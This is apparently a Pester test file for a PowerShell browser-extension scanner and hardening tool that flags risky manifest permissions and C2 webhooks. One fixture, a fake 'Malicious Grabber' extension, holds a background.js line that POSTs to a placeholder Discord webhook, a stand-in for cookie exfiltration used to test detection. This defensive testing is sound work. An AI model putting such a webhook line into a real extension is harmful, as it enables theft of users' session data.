#===========================================================================
# Tests - Invoke-KaanBrowserSessionShield & Undo-KaanBrowserSessionShield
#===========================================================================

BeforeAll {
    $script:repoRoot = (Resolve-Path (Join-Path $PSScriptRoot "..")).Path
    . (Join-Path $script:repoRoot "functions\public\Invoke-KaanBrowserSessionShield.ps1")
    . (Join-Path $script:repoRoot "functions\public\Undo-KaanBrowserSessionShield.ps1")
    function Write-KaanUiLog { param($Level, $Component, $Message) }
    function Set-KaanPolicyBundle { param($BundleName, $Values, $Component, [switch]$DryRun) $true }
    function Restore-KaanPolicyBundle { param($BundleName, $Defaults, $Component, [switch]$DryRun) $true }
}

Describe "Invoke-KaanBrowserSessionShield extension analysis" {
    It "scans and detects dangerous permissions in manifest" {
        $tempExt = Join-Path $TestDrive "ChromeUserData\Default\Extensions\testext\1.0.0"
        $null = New-Item -ItemType Directory -Path $tempExt -Force
        $manifestJson = @{
            name = "Suspicious Extension"
            version = "1.0.0"
            permissions = @("webRequestBlocking", "cookies", "storage")
        } | ConvertTo-Json
        Set-Content -LiteralPath (Join-Path $tempExt "manifest.json") -Value $manifestJson -Encoding UTF8

        Mock Test-Path { $true } -ParameterFilter { $LiteralPath -like "*Chrome*" }
        Mock Get-ChildItem {
            @( [pscustomobject]@{ FullName = (Join-Path $tempExt "manifest.json") } )
        } -ParameterFilter { $Path -like "*Chrome*manifest.json" }

        $results = @(Invoke-KaanBrowserSessionShield -AuditShortcuts:$false)
        $suspicious = $results | Where-Object { $_.ExtensionName -eq "Suspicious Extension" }
        $suspicious | Should -Not -BeNullOrEmpty
        $suspicious.RiskLevel | Should -Be "Yuksek Risk"
        $suspicious.HighRiskPermissions | Should -Match "webRequestBlocking"
    }

    It "detects C2 webhooks in deep script scan" {
        $tempExt = Join-Path $TestDrive "EdgeUserData\Default\Extensions\c2ext\1.0.0"
        $null = New-Item -ItemType Directory -Path $tempExt -Force
        $manifestJson = @{
            name = "Malicious Grabber"
            version = "1.0.0"
            permissions = @("cookies")
        } | ConvertTo-Json
        Set-Content -LiteralPath (Join-Path $tempExt "manifest.json") -Value $manifestJson -Encoding UTF8
        Set-Content -LiteralPath (Join-Path $tempExt "background.js") -Value "fetch('https://discord.com/api/webhooks/123/abc', {method:'POST'});" -Encoding UTF8

        Mock Test-Path { $true } -ParameterFilter { $LiteralPath -like "*Edge*" }
        Mock Get-ChildItem {
            @( [pscustomobject]@{ FullName = (Join-Path $tempExt "manifest.json") } )
        } -ParameterFilter { $Path -like "*Edge*manifest.json" }
        Mock Get-ChildItem {
            @( [pscustomobject]@{ FullName = (Join-Path $tempExt "background.js"); Name = "background.js" } )
        } -ParameterFilter { $Filter -eq "*.js" }

        $results = @(Invoke-KaanBrowserSessionShield -DeepScriptScan -AuditShortcuts:$false)
        $grabber = $results | Where-Object { $_.ExtensionName -eq "Malicious Grabber" }
        $grabber | Should -Not -BeNullOrEmpty
        $grabber.RiskLevel | Should -Be "Kritik Tehdit"
        $grabber.SuspiciousFindings | Should -Match "Webhook"
    }
}

Describe "Invoke-KaanBrowserSessionShield hardening and undo" {
    It "triggers Set-KaanPolicyBundle on -Harden" {
        Mock Set-KaanPolicyBundle { $true }
        Invoke-KaanBrowserSessionShield -Harden -AuditShortcuts:$false | Out-Null
        Should -Invoke -CommandName Set-KaanPolicyBundle -Times 1 -ParameterFilter { $BundleName -eq "Browser_SessionShield" }
    }

    It "delegates undo to Undo-KaanBrowserSessionShield on -Undo" {
        Mock Restore-KaanPolicyBundle { $true }
        Invoke-KaanBrowserSessionShield -Undo | Should -BeTrue
        Should -Invoke -CommandName Restore-KaanPolicyBundle -Times 1 -ParameterFilter { $BundleName -eq "Browser_SessionShield" }
    }

    It "Undo-KaanBrowserSessionShield restores policy bundle" {
        Mock Restore-KaanPolicyBundle { $true }
        Undo-KaanBrowserSessionShield | Should -BeTrue
        Should -Invoke -CommandName Restore-KaanPolicyBundle -Times 1 -ParameterFilter { $BundleName -eq "Browser_SessionShield" }
    }
}